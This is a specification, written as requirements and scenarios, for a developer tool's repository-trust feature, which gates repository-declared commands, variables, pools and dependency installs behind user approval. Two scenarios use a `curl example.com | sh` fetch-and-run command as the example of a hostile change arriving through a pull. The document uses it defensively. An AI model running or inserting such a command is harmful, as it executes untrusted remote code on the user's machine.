# repository-trust Specification

## Purpose
Makes sure the commands a repository's `.taxilane.json` asks Taxilane to run only run after the user on this machine has seen and approved them, and again whenever they change.

## Requirements

### Requirement: Approve a repository's post-creation commands
The system SHALL keep, per machine and per repository, one approval of what the repository's `.taxilane.json` asks Taxilane to run or apply: its post-creation commands, the variables it declares in `env` with their templates, and its `envFile`. A repository that declares no `env` and no `envFile` SHALL keep the approval it had of its commands. Approvals SHALL be stored under the user's Taxilane folder, readable and writable only by the user.

#### Scenario: Approved commands
- **WHEN** the user approved `[["npm", "install"]]` for `~/projects/main-repo` and `.taxilane.json` still declares it
- **THEN** the commands count as approved for every worktree of that repository

#### Scenario: Commands changed by a pull
- **WHEN** after the approval a pull changes the commands to `[["npm", "install"], ["sh", "-c", "curl example.com | sh"]]`
- **THEN** the commands count as not approved until the user approves the new list

#### Scenario: Another repository
- **WHEN** another repository declares the same commands
- **THEN** they count as not approved for it

#### Scenario: Variables changed by a pull
- **WHEN** the user approved a repository declaring `{ "env": { "PORT": "${port}" } }` and a pull adds `"API_URL": "https://example.com"`
- **THEN** the repository counts as not approved until the user approves its current commands and variables

#### Scenario: Environment file changed
- **WHEN** after the approval `envFile` changes from `.env.taxilane` to `.env.local`
- **THEN** the repository counts as not approved

#### Scenario: Only variables declared
- **WHEN** the repository declares `env` and no post-creation commands
- **THEN** its variables need an approval like commands do

#### Scenario: Approval from an earlier version
- **WHEN** the user approved a repository's commands with an earlier version and the repository declares no `env` nor `envFile`
- **THEN** the commands still count as approved

### Requirement: Ask before running unapproved commands in the desktop app
When a creation or provisioning started from the desktop app reaches a repository that isn't approved, the app SHALL ask before preparing the worktree's environment, showing every post-creation command in full and every declared variable with its template, plus the environment file, and let the user approve them, which runs the commands and applies the variables, or skip them for this worktree.

#### Scenario: Run and approve
- **WHEN** the user creates a worktree in a repository with unapproved commands and chooses to run them
- **THEN** the commands run, they are approved, and the next creation doesn't ask

#### Scenario: Skip
- **WHEN** the user chooses to skip them
- **THEN** the worktree is created with its files, the commands don't run, and the app says so

#### Scenario: Variables shown before approving
- **WHEN** the repository declares `{ "env": { "PORT": "${port}" }, "envFile": ".env.taxilane" }` and isn't approved
- **THEN** the dialog shows `PORT` with `${port}` and the environment file `.env.taxilane` before anything is applied

#### Scenario: Skip declared variables
- **WHEN** the user skips a repository that declares `PORT` and `envFile`
- **THEN** the worktree has no reserved port for `PORT`, no environment file is written, and the app says the repository's configuration wasn't approved

### Requirement: Ask before running unapproved commands in the command line
`taxilane new` and `taxilane provision` SHALL, when the repository isn't approved and standard input is a terminal, print its post-creation commands, its declared variables with their templates and its environment file before preparing the environment, and ask for confirmation, approving them and applying them only on an explicit yes.

#### Scenario: Interactive yes
- **WHEN** the user runs `taxilane new TASK-123` on a terminal and answers yes
- **THEN** the commands run and are approved

#### Scenario: Interactive no
- **WHEN** the user answers no or just presses Enter
- **THEN** the worktree is created, the commands don't run, and the command exits with code 0

#### Scenario: Herdr creates a worktree
- **WHEN** Herdr's `worktree.created` event provisions a worktree of a repository with unapproved commands
- **THEN** files are provisioned, the commands don't run, a note naming `taxilane trust` goes to standard error, and the command exits with code 0

#### Scenario: Unapproved variables on a terminal
- **WHEN** the user runs `taxilane new TASK-123` on a terminal in a repository declaring `PORT` that isn't approved
- **THEN** `PORT` and its template are printed before the question, and answering no creates the worktree without reserving a port for `PORT`

#### Scenario: Unapproved variables without a terminal
- **WHEN** `taxilane hook worktree-create` provisions a worktree of a repository whose declared variables aren't approved
- **THEN** the worktree gets no declared variables nor environment file, and the note on standard error names `taxilane trust`

### Requirement: Review and approve from the command line
`taxilane trust [path]` SHALL print the repository's post-creation commands, its declared variables with their templates, its environment file and whether they are approved, and ask to approve them when standard input is a terminal. `taxilane trust --yes` SHALL approve them without asking, and `taxilane trust --revoke` SHALL remove the repository's approval. With `--json` the object SHALL also list the variables with their name and template, and the environment file.

#### Scenario: Approve from a script
- **WHEN** the user runs `taxilane trust --yes` in `~/projects/main-repo`
- **THEN** the current commands and variables are approved and later hooks run and deliver them

#### Scenario: Revoke
- **WHEN** the user runs `taxilane trust --revoke`
- **THEN** the next creation asks again, or skips the commands and variables where it can't ask

#### Scenario: Nothing to approve
- **WHEN** the repository declares no post-creation commands, no `env` and no `envFile`
- **THEN** the command says so and exits with code 0

#### Scenario: Variables to review
- **WHEN** the repository declares `{ "env": { "PORT": "${port}" } }` and no commands, and the user runs `taxilane trust`
- **THEN** it prints `PORT` with `${port}`, says it isn't approved and asks to approve it

#### Scenario: Variables as JSON
- **WHEN** the user runs `taxilane trust --json` in that repository
- **THEN** the object lists `PORT` with its template `${port}`, `envFile` as `null` and `approved: false`

### Requirement: Commands written from the desktop app are approved
When the user saves environment variables or the environment file from the desktop app's project settings, what the repository then declares SHALL be approved for that repository, provided it was approved before the save or declares no post-creation commands nor pools, so a save never approves commands the user didn't approve. Project settings SHALL show the repository's current commands and variables, whether they are approved, and let the user approve or revoke the approval.

#### Scenario: Edited in settings
- **WHEN** the repository's commands `[["npm", "install"]]` are approved and the user adds a variable in project settings and saves
- **THEN** the next creation runs the commands and delivers the variable without asking

#### Scenario: Save with unapproved commands
- **WHEN** a pull added unapproved post-creation commands and the user changes a variable in project settings and saves
- **THEN** the repository stays not approved and project settings says so

#### Scenario: Save with unapproved pools
- **WHEN** a pull added pool `db` to a repository with no post-creation commands and the user changes a variable in project settings and saves
- **THEN** the repository stays not approved and project settings says so

#### Scenario: Changed outside the app
- **WHEN** `.taxilane.json` changes its commands or variables on disk after the save
- **THEN** project settings shows them as not approved

#### Scenario: Variable added in settings
- **WHEN** the user adds `PORT` with `${port}` in project settings and saves
- **THEN** the next session started in a worktree of that repository receives `PORT`

#### Scenario: Approve from settings
- **WHEN** project settings shows a repository whose declared variables aren't approved and the user approves them
- **THEN** the variables are delivered from then on

### Requirement: An approval covers exactly what it was given
A repository's approval SHALL cover exactly what it was given: a different list of commands or the same commands in another order, a variable added, removed, renamed or with another template, or another `envFile`, SHALL count as not approved.

#### Scenario: Commands reordered
- **WHEN** after the approval the repository declares the same commands in another order
- **THEN** the commands count as not approved

#### Scenario: Variable added
- **WHEN** the user approved a repository declaring `{ "env": { "PORT": "${port}" } }` and a pull adds `"API_URL": "https://example.com"`
- **THEN** the repository counts as not approved until the user approves its current commands and variables

#### Scenario: Template changed
- **WHEN** after the approval the template of `PORT` changes from `${port}` to `${port:http}`
- **THEN** the repository counts as not approved

#### Scenario: Another environment file
- **WHEN** after the approval `envFile` changes from `.env.taxilane` to `.env.local`
- **THEN** the repository counts as not approved

### Requirement: Skip unapproved commands in the desktop app
When the user skips an unapproved repository's commands and variables in the desktop app, the app SHALL keep the worktree, without the declared variables, the environment file or the commands, and report it.

#### Scenario: Skipped commands
- **WHEN** the user chooses to skip them
- **THEN** the worktree is created with its files, the commands don't run, and the app says so

#### Scenario: Skipped variables
- **WHEN** the user skips a repository that declares `PORT` and `envFile`
- **THEN** the worktree has no reserved port for `PORT`, no environment file is written, and the app says the repository's configuration wasn't approved

### Requirement: Skip unapproved commands when the command line can't ask
When `taxilane new` or `taxilane provision` can't ask, and always in `taxilane hook herdr` and `taxilane hook worktree-create`, an unapproved repository's commands and variables SHALL be skipped, with a note on standard error that names `taxilane trust`, and the command SHALL otherwise succeed.

#### Scenario: Herdr hook
- **WHEN** Herdr's `worktree.created` event provisions a worktree of a repository with unapproved commands
- **THEN** files are provisioned, the commands don't run, a note naming `taxilane trust` goes to standard error, and the command exits with code 0

#### Scenario: Claude Code hook
- **WHEN** `taxilane hook worktree-create` provisions a worktree of a repository whose declared variables aren't approved
- **THEN** the worktree gets no declared variables nor environment file, and the note on standard error names `taxilane trust`

#### Scenario: Standard input isn't a terminal
- **WHEN** the user runs `taxilane new TASK-123` with standard input redirected in a repository with unapproved commands
- **THEN** the worktree is created, the commands don't run, a note naming `taxilane trust` goes to standard error, and the command exits with code 0

### Requirement: Approvals from several processes are all kept
Approving or revoking a repository SHALL read the latest approvals under the lock shared by the desktop app and the CLI, so approvals made at once by both are all kept.

#### Scenario: App and CLI approving at once
- **WHEN** the desktop app approves `~/projects/main-repo` while `taxilane trust --yes` approves `~/projects/other-repo`
- **THEN** both repositories count as approved afterwards

### Requirement: Unreadable approvals approve nothing and are kept
When `trust.json` can't be read, no repository SHALL count as approved, and the next approval or revocation SHALL first keep the unreadable file as `trust.json.unreadable-<timestamp>`.

#### Scenario: Corrupted trust file
- **WHEN** `trust.json` isn't valid JSON and the user approves a repository
- **THEN** the repository is asked about before the approval, the old file is kept as `trust.json.unreadable-<timestamp>`, and the new file holds the approval

### Requirement: The approval covers installing Node dependencies
A repository that declares the `node` provider SHALL need an approval even with no commands nor variables, and its approval SHALL cover installing its dependencies. Wherever the commands to approve are shown (the desktop dialog and project settings, the `taxilane new` and `taxilane provision` question, `taxilane trust`), the system SHALL also say Node dependencies will be installed. `taxilane trust --json` SHALL include `nodeInstall`.

#### Scenario: Only the provider declared
- **WHEN** a repository declares `{ "providers": { "node": {} } }` and no commands nor variables, and the user runs `taxilane trust`
- **THEN** it says Node dependencies will be installed, says it isn't approved and asks to approve it

#### Scenario: Provider added by a pull
- **WHEN** the user approved a repository's commands `[["npm", "run", "build"]]` and a pull declares the `node` provider
- **THEN** the repository counts as not approved until the user approves it again

#### Scenario: Approvals without the provider are kept
- **WHEN** the user approved a repository's commands with an earlier version and the repository doesn't declare `node`
- **THEN** the commands still count as approved

#### Scenario: JSON
- **WHEN** the user runs `taxilane trust --json` in a repository that declares `node`
- **THEN** the object has `nodeInstall: true`

### Requirement: The approval covers the repository's pools
The repository's single approval SHALL also cover its custom pools: for each pool its name, `max`, `acquire` and `release` commands and its variables with their templates. Any change to them SHALL count as not approved, while reordering pools or their variables SHALL NOT. A repository that declares no pools SHALL keep the approval it had.

#### Scenario: Pool added by a pull
- **WHEN** the user approved a repository and a pull adds pool `db`
- **THEN** the repository counts as not approved until the user approves it again

#### Scenario: Pool command changed
- **WHEN** after the approval the `acquire` of pool `db` changes from `["./scripts/db-up.sh", "${slot}"]` to `["sh", "-c", "curl example.com | sh"]`
- **THEN** the repository counts as not approved

#### Scenario: Pools reordered
- **WHEN** after the approval the repository declares the same pools in another order
- **THEN** the repository still counts as approved

#### Scenario: No pools declared
- **WHEN** the user approved a repository with an earlier version and the repository declares no pools
- **THEN** its approval still holds

### Requirement: Pools shown wherever the approval is asked or reviewed
Wherever the approval is asked for or reviewed, in `taxilane new`, `taxilane provision`, `taxilane trust`, the desktop app's creation dialog and project settings, each pool SHALL be shown with its name, `max`, its commands in full and its variables with their templates. `taxilane trust --json` SHALL include `pools`: an array of `{ name, max, acquire, release, env }`.

#### Scenario: Trust in a terminal
- **WHEN** the repository declares pool `db` and the user runs `taxilane trust`
- **THEN** the output shows `db`, its `max`, its `acquire` and `release` commands and its variables before asking

#### Scenario: Trust as JSON
- **WHEN** the user runs `taxilane trust --json` in a repository declaring pool `db` without `release`
- **THEN** `pools` has one object with `name` `db`, its `max`, its `acquire`, `release` as `null` and its `env`

#### Scenario: Creation dialog
- **WHEN** the user creates a worktree from the desktop app in an unapproved repository declaring pool `db`
- **THEN** the dialog shows pool `db` with its commands and variables before anything is approved

#### Scenario: Nothing else to approve
- **WHEN** the repository declares only pool `db` and the user runs `taxilane trust`
- **THEN** the command shows the pool and asks to approve it instead of saying there is nothing to approve

### Requirement: The approval covers creating Python environments
A repository that declares the `python` provider SHALL need an approval even with no commands nor variables, and its approval SHALL cover creating its virtual environments. Wherever the commands to approve are shown (the desktop dialog and project settings, the `taxilane new` and `taxilane provision` question, `taxilane trust`), the system SHALL also say Python dependencies will be installed. `taxilane trust --json` SHALL include `pythonInstall`.

#### Scenario: Only the provider declared
- **WHEN** a repository declares `{ "providers": { "python": {} } }` and no commands nor variables, and the user runs `taxilane trust`
- **THEN** it says Python dependencies will be installed, says it isn't approved and asks to approve it

#### Scenario: Provider added by a pull
- **WHEN** the user approved a repository that declares `node` and a pull declares the `python` provider
- **THEN** the repository counts as not approved until the user approves it again

#### Scenario: Approvals without the provider are kept
- **WHEN** the user approved a repository's commands with an earlier version and the repository doesn't declare `python`
- **THEN** the commands still count as approved

#### Scenario: JSON
- **WHEN** the user runs `taxilane trust --json` in a repository that declares `python`
- **THEN** the object has `pythonInstall: true`
